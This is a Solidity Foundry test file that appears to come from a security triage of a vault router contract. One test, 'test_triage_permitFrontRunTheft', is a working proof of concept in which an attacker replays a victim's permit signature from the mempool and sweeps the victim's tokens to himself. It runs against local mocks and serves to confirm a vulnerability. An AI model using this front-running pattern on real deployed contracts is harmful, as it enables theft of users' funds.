// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {ERC1967Proxy} from "@openzeppelin/contracts/proxy/ERC1967/ERC1967Proxy.sol";
import {VaultRouter} from "../../contracts/core/VaultRouter.sol";
import {Command, MultiCommand} from "../../contracts/core/MultiCommand.sol";
import {Commands} from "../../contracts/core/router/Commands.sol";
import {IWETH} from "../../contracts/interfaces/tokens/IWETH.sol";
import {WETH} from "../../contracts/mocks/WETH.sol";
import {ERC20Mock} from "../../contracts/mocks/ERC20Mock.sol";

contract TriageRouterTest is Test {
    VaultRouter router;
    ERC20Mock token;
    address owner = address(this);
    uint256 victimKey = 0xA11CE;
    address victim;
    address attacker = address(0xBAD);

    function setUp() public {
        WETH weth = new WETH();
        VaultRouter impl = new VaultRouter();
        router = VaultRouter(
            payable(
                address(new ERC1967Proxy(address(impl), abi.encodeCall(VaultRouter.initialize, (owner, IWETH(address(weth))))))
            )
        );
        token = new ERC20Mock("Tok", "TOK", 1_000_000e18, owner);
        victim = vm.addr(victimKey);
        token.transfer(victim, 1000e18);
    }

    // r3c5bb0-s01 / rb9aa4b-s01: PULL_TOKEN with any input mapping is rejected, while other commands accept mappings.
    function test_triage_pullTokenWithMappingRejected() public {
        vm.startPrank(victim);
        token.approve(address(router), 100e18);
        Command[] memory cmds = new Command[](1);
        uint256 action = uint256(Commands.PULL_TOKEN) | (uint256(1) << 32); // input mapping slot1 -> callstack[0]
        cmds[0] = Command(action, abi.encode(address(token), uint256(100e18)));
        vm.expectRevert(abi.encodeWithSelector(MultiCommand.InvalidCommand.selector, action));
        router.execute(cmds);

        // Same mapping accepted for PULL_TOKEN_FROM (uses actionToExecute)
        uint256 action2 = uint256(Commands.PULL_TOKEN_FROM) | (uint256(1) << 32);
        cmds[0] = Command(action2, abi.encode(address(token), victim, uint256(100e18)));
        router.execute(cmds); // callstack[0] == 0 -> amount 0 pulled, but no revert
        vm.stopPrank();
    }

    // r3c5bb0-d01: anyone can replay a victim's PULL_TOKEN_WITH_PERMIT signature (from the mempool) and sweep the tokens.
    function test_triage_permitFrontRunTheft() public {
        uint256 amount = 500e18;
        uint256 deadline = block.timestamp + 1 hours;
        bytes32 structHash = keccak256(
            abi.encode(
                keccak256("Permit(address owner,address spender,uint256 value,uint256 nonce,uint256 deadline)"),
                victim,
                address(router),
                amount,
                token.nonces(victim),
                deadline
            )
        );
        bytes32 digest = keccak256(abi.encodePacked("\x19\x01", token.DOMAIN_SEPARATOR(), structHash));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(victimKey, digest);

        // Attacker copies (v,r,s) from the victim's pending execute() and front-runs with a sweep to himself.
        Command[] memory cmds = new Command[](2);
        cmds[0] = Command(
            Commands.PULL_TOKEN_WITH_PERMIT,
            abi.encode(address(token), amount, victim, deadline, v, r, s)
        );
        cmds[1] = Command(Commands.SWEEP_TOKENS, abi.encode(address(token), attacker));
        vm.prank(attacker);
        router.execute(cmds);

        assertEq(token.balanceOf(attacker), amount, "attacker took victim tokens");
        assertEq(token.balanceOf(victim), 1000e18 - amount);
    }
}
